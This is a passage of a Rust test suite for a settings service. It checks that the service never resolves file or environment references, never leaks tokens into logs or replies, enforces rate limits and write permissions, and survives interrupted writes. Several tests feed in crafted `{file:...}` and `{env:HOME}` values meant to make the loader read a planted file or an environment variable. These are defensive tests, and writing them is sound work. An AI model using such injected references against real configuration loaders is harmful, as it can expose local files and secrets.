        serde_json::to_value(&loaded.config).unwrap()["tui"]["permission_mode"],
        "yolo"
    );
    assert!(loaded.env_used.is_empty(), "{:?}", loaded.env_used);
    let file = hae_config::write::snapshot(&w.global()).unwrap().value;
    let models: Vec<&String> = file["models"]
        .as_object()
        .map(|m| m.keys().collect())
        .unwrap_or_default();
    for id in &models {
        assert_eq!(
            file["models"][id.as_str()],
            json!({"enable_thinking": true})
        );
    }
    assert!(models.iter().any(|m| m.as_str() == "x/y\\"), "{models:?}");
    // ST6m (SETTINGS-UI §7.1): a server added from the page is in the server list, written word for word; the
    // settings file holds `learn` and `models` only.
    assert_eq!(file.as_object().unwrap().len(), 2, "{file}");
    let list = hae_config::mcp_write::read_user_servers(&w.global()).unwrap();
    assert_eq!(list["srv"]["command"], json!(words));
    // Invalid UTF-8 never reaches the host: its input is a `serde_json::Value`, and the wire's
    // parser refuses a lone surrogate.
    assert!(serde_json::from_str::<Value>(r#""\ud800""#).is_err());
}

/// Shapes of `{env:` and `{file:` a filter could miss: split over two list items (never joined),
/// with the `:` escaped in JSON (the same text once decoded), inside an object's name, a key of a
/// whole entry, a model id; each is refused or stays literal, and the loader reads nothing new.
#[tokio::test(start_paused = true)]
async fn a_reference_in_any_shape_is_never_read() {
    let w = world(json!({}));
    let c = connect(&w.slots, browser());
    let planted = w.dir.path().join("planted");
    std::fs::write(&planted, PLANTED).unwrap();
    let file_ref = format!("{{file:{}}}", planted.display());
    let decoded: Value =
        serde_json::from_str(&format!("\"{{file\\u003a{}}}\"", planted.display())).unwrap();
    for (path, value) in [
        (json!(["ui", "favorite_models"]), json!([file_ref.clone()])),
        (json!(["ui", "favorite_models"]), json!([decoded])),
        (
            json!(["ui", "favorite_models"]),
            json!(["a/{file:", format!("{}}}", planted.display())]),
        ),
        (json!(["knowledge", "languages"]), json!([file_ref.clone()])),
        (
            json!(["knowledge", "model", "model"]),
            json!(format!("a/{file_ref}")),
        ),
        (
            json!(["mcp", "x"]),
            json!({"type": "local", "command": ["/bin/x", file_ref.clone()]}),
        ),
        (
            json!(["mcp", "x"]),
            json!({"type": "remote", "url": format!("https://h.example/{file_ref}")}),
        ),
        (json!(["mcp", "x", "cwd"]), json!(file_ref.clone())),
        (
            json!(["models", format!("a/{file_ref}"), "enable_thinking"]),
            json!(true),
        ),
        (
            json!(["forge", "h.example", "ca_file"]),
            json!(file_ref.clone()),
        ),
        (json!(["web", "allow_domains"]), json!(["{env:HOME}"])),
    ] {
        tokio::time::advance(Duration::from_secs(61)).await;
        let _ = set_through(&w, &c.id, &[(path, Some(value))]).await;
    }
    let loaded = w.load();
    let all = serde_json::to_string(&loaded.config).unwrap();
    assert!(!all.contains(PLANTED), "a file was read into the config");
    assert!(loaded.env_used.is_empty(), "{:?}", loaded.env_used);
    assert!(
        !w.text().contains("{file:") && !w.text().contains("{env:"),
        "{}",
        w.text()
    );
}

// ---- 6. Secrets ---------------------------------------------------------------------------------

/// T68-002: an address's path and query (where a token travels: S1 serves an address as
/// `scheme://host/…` for that reason) reach the log, and `settings/get` serves them back in
/// `recent`, when a server is added or removed; `team.repository` (an address whose row name
/// does not end in `url`) is served whole in `value` and `mine`.
#[tokio::test(start_paused = true)]
async fn an_addresss_token_reaches_no_log_line_and_no_reply() {
    let w = world(json!({
        "mcp": {"old": {"type": "remote", "url": format!("https://mcp.example/sse?token={URL_TOKEN}")}},
        "team": {"repository": format!("https://oauth2:{URL_TOKEN}@git.example/team/k.git")},
    }));
    let c = connect(&w.slots, browser());
    let mut found = Vec::new();
    let got = get(&w, &c.id).await;
    for r in got["rows"].as_array().unwrap() {
        if r.to_string().contains(URL_TOKEN) {
            found.push(format!("get row {}", r["key"]));
        }
    }
    set_through(&w, &c.id, &[(json!(["mcp", "old"]), None)])
        .await
        .unwrap();
    tokio::time::advance(Duration::from_secs(61)).await;
    set_through(
        &w,
        &c.id,
        &[(
            json!(["mcp", "new"]),
            Some(json!({"type": "remote", "url": format!("https://mcp.example/{URL_TOKEN}/sse")})),
        )],
    )
    .await
    .unwrap();
    for e in w.log() {
        if e.to_string().contains(URL_TOKEN) {
            found.push(format!("log line {} {}", e["id"], e["changes"][0]["key"]));
        }
    }
    let got = get(&w, &c.id).await;
    for e in got["recent"].as_array().unwrap() {
        if e.to_string().contains(URL_TOKEN) {
            found.push(format!("get recent {}", e["id"]));
        }
    }
    assert!(found.is_empty(), "{found:#?}");
}

/// What holds of R5: a key, a header, a server's variable and a URL's user info reach no reply,
/// no error and no log line, whatever verb or refusal; an `invalid_value` or a broken file names
/// a place and never the file's text.
#[tokio::test(start_paused = true)]
async fn no_refusal_echoes_a_secret_from_the_file() {
    let w = world(json!({
        "provider": {"api_key": PLANTED, "headers": {"X-Token": PLANTED}},
        "mcp": {"docs": {"type": "local", "command": ["/bin/docs"], "environment": {"TOKEN": PLANTED}},
                "web": {"type": "remote", "url": format!("https://u:{PLANTED}@mcp.example/sse"), "headers": {"A": PLANTED}}},
    }));
    let c = connect(&w.slots, browser());
    let mut texts = vec![get(&w, &c.id).await.to_string()];
    for (path, value) in [
        (
            json!(["mcp", "docs", "environment", "TOKEN"]),
            Some(json!("x")),
        ),
        (
            json!(["mcp", "docs", "environment"]),
            Some(json!({"TOKEN": PLANTED})),
        ),
        (
            json!(["mcp", "web", "url"]),
            Some(json!("https://o.example/")),
        ),
        (json!(["mcp", "web", "headers"]), None),
        (json!(["mcp", "web"]), None),
        (json!(["provider", "api_key"]), None),
        (json!(["provider", "headers", "X-Token"]), None),
        (json!(["mcp", "docs", "command"]), Some(json!([PLANTED]))),
        (json!(["mcp", "docs", "timeout_ms"]), Some(json!(PLANTED))),
        (json!(["compaction", "auto"]), Some(json!(PLANTED))),
    ] {
        tokio::time::advance(Duration::from_secs(61)).await;
        match set_through(&w, &c.id, &[(path, value)]).await {
            Ok(v) => texts.push(v.to_string()),
            Err(e) => texts.push(format!("{} {:?}", e.message, e.data)),
        }
    }
    texts.push(get(&w, &c.id).await.to_string());
    for t in &texts {
        assert!(!t.contains(PLANTED), "{t}");
    }
    assert!(!w.log_text().contains(PLANTED), "{}", w.log_text());
    // A value the loader refuses (`invalid_value`) and a file that does not parse.
    w.slots.host().settings().forget(&c.id);
    std::fs::write(
        w.global().join("hae.jsonc"),
        format!("{{\"compaction\": {{\"auto\": \"{PLANTED}\"}}}}"),
    )
    .unwrap();
    let got = get(&w, &c.id).await;
    assert!(!got.to_string().contains(PLANTED), "{}", got["file"]);
    std::fs::write(
        w.global().join("hae.jsonc"),
        format!("{{\"a\": \"{PLANTED}\" \"b\"}}"),
    )
    .unwrap();
    let got = get(&w, &c.id).await;
    assert!(!got.to_string().contains(PLANTED), "{}", got["file"]);
    let e = hae_host::settings::set(
        &w.slots,
        &c.id,
        json!({"changes": [{"path": ["compaction", "auto"], "value": true, "h": "absent"}]}),
    )
    .await
    .unwrap_err();
    assert!(!format!("{e:?}").contains(PLANTED), "{e:?}");
}

// ---- 7. Rate limits -----------------------------------------------------------------------------

/// The bounds are per connection (R3, `[A8]` (c)): each connection writes 30 direct changes and
/// draws 6 confirmations a minute; N connections get N times that (the design promises no more,
/// T68-round). What protects the record is `[A8]` (b): a weakening no terminal has seen is never
/// rotated out by harmless saves, and the page's "Keep it" does not release it.
#[tokio::test(start_paused = true)]
async fn the_bounds_are_per_connection_and_a_weakening_is_never_rotated_out() {
    let w = world(json!({}));
    let conns: Vec<_> = (0..3).map(|_| connect(&w.slots, browser())).collect();
    for c in &conns {
        for i in 0..30 {
            set(
                &w,
                &c.id,
                &[(json!(["compaction", "auto"]), Some(json!(i % 2 == 0)))],
            )
            .await
            .unwrap();
        }
        let e = set(
            &w,
            &c.id,
            &[(json!(["compaction", "auto"]), Some(json!(true)))],
        )
        .await
        .unwrap_err();
        assert_eq!(reason(&e), "too_many");
    }
    assert_eq!(w.log().len(), 90);
    // A weakening, then more than 500 harmless lines, then a real save.
    let w = world(json!({}));
    let c = connect(&w.slots, browser());
    set_through(
        &w,
        &c.id,
        &[(
            json!(["forge", "git.home.lan"]),
            Some(json!({"kind": "gitea", "allow_private": true})),
        )],
    )
    .await
    .unwrap();
    let weak = w.log()[0].clone();
    assert_eq!(weak["weakening"], true, "{weak}");
    let weak_id = weak["id"].as_u64().unwrap();
    hae_host::settings::seen(&w.slots, &c.id, json!({"entries": [weak_id]}))
        .await
        .unwrap();
    let lines: Vec<Value> = (0..520)
        .map(|i| {
            entry(
                weak_id + 1 + i,
                json!([change(&["compaction", "auto"], json!(true), json!(false))]),
            )
        })
        .collect();
    plant_log(&w, &lines);
    tokio::time::advance(Duration::from_secs(61)).await;
    set(
        &w,
        &c.id,
        &[(json!(["compaction", "prune"]), Some(json!(true)))],
    )
    .await
    .unwrap();
    let log = w.log();
    assert!(log.len() <= 501, "{}", log.len());
    assert!(
        log.iter().any(|e| e["id"] == weak_id),
        "the weakening was rotated out"
    );
}

// ---- 8. Who may write ---------------------------------------------------------------------------

/// An unpaired, read-only, non-interactive or auto-responding connection, and a connection id
/// that does not exist, call no verb: `get` included where it is not paired and interactive.
#[tokio::test]
async fn no_connection_but_a_paired_person_reads_or_writes() {
    let w = world(json!({}));
    let before = w.file();
    let infos = [
        hae_host::ConnectionInfo::default(),
        hae_host::ConnectionInfo {
            paired: true,
            ..Default::default()
        },
        hae_host::ConnectionInfo {
            interactive: false,
            ..browser()
        },
        hae_host::ConnectionInfo {
            auto_respond: true,
            ..browser()
        },
    ];
    for info in infos {
        let conn = connect(&w.slots, info.clone());
        let e = hae_host::settings::get(&w.slots, &conn.id, json!({}))
            .await
            .unwrap_err();
        assert!(
            [codes::OP_NOT_ALLOWED, codes::SETTINGS_REFUSED].contains(&e.code),
            "{info:?} {e:?}"
        );
    }
    let calls = [
        ("get", json!({})),
        (
            "set",
            json!({"changes": [{"path": ["compaction", "auto"], "value": false, "h": "absent"}]}),
        ),
        ("confirm", json!({"id": "0", "hash": "0"})),
        ("undo", json!({"entry": 1})),
        ("seen", json!({"entries": [1]})),
        ("file", json!({"fix": "private"})),
    ];
    for (verb, params) in calls {
        let conn = "no-such-connection";
        let answer = match verb {
            "get" => hae_host::settings::get(&w.slots, conn, params).await,
            "set" => hae_host::settings::set(&w.slots, conn, params).await,
            "confirm" => hae_host::settings::confirm(&w.slots, conn, params).await,
            "undo" => hae_host::settings::undo(&w.slots, conn, params).await,
            "seen" => hae_host::settings::seen(&w.slots, conn, params).await,
            _ => hae_host::settings::file(&w.slots, conn, params).await,
        };
        assert!(answer.is_err(), "{verb}");
    }
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty());
}

// ---- 9. The writer under a failure -------------------------------------------------------------

/// A write that cannot finish (its temporary file cannot be made: a folder planted at its name,
/// or a settings folder that refuses new files) leaves the old file byte for byte, logs nothing,
/// and a leftover half-written temporary file from a crash is not read and goes at the next
/// write. A crash between the temporary file and the rename is not reachable from a test
/// (no fault point): the rename is the only step that replaces the file.
#[tokio::test(start_paused = true)]
async fn an_interrupted_write_leaves_the_old_file() {
    use std::os::unix::fs::PermissionsExt;
    let w = world_text("// mine\n{\"learn\": {\"ledger\": false}}\n", &[]);
    let c = connect(&w.slots, browser());
    let before = w.file();
    let tmp = w
        .global()
        .join(format!(".hae.jsonc.{}.tmp", std::process::id()));
    std::fs::create_dir(&tmp).unwrap();
    std::fs::write(tmp.join("keep"), "x").unwrap();
    let e = set(
        &w,
        &c.id,
        &[(json!(["compaction", "auto"]), Some(json!(false)))],
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "file_refused", "{e:?}");
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty());
    std::fs::remove_dir_all(&tmp).unwrap();
    // The folder refuses new files.
    std::fs::set_permissions(w.global(), std::fs::Permissions::from_mode(0o500)).unwrap();
    tokio::time::advance(Duration::from_secs(1)).await;
    let answer = set(
        &w,
        &c.id,
        &[(json!(["compaction", "auto"]), Some(json!(false)))],
    )
    .await;
    std::fs::set_permissions(w.global(), std::fs::Permissions::from_mode(0o700)).unwrap();
    assert!(answer.is_err(), "{answer:?}");
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty());
    // A crash left half a file under the temporary name.
    std::fs::write(&tmp, "{\"compaction\": {\"au").unwrap();
    set(
        &w,
        &c.id,
        &[(json!(["compaction", "auto"]), Some(json!(false)))],
    )
    .await
    .unwrap();
    assert!(!tmp.exists());
    assert!(w.text().starts_with("// mine"), "{}", w.text());
    assert!(!w.load().config.compaction.auto, "the new file loads");
}
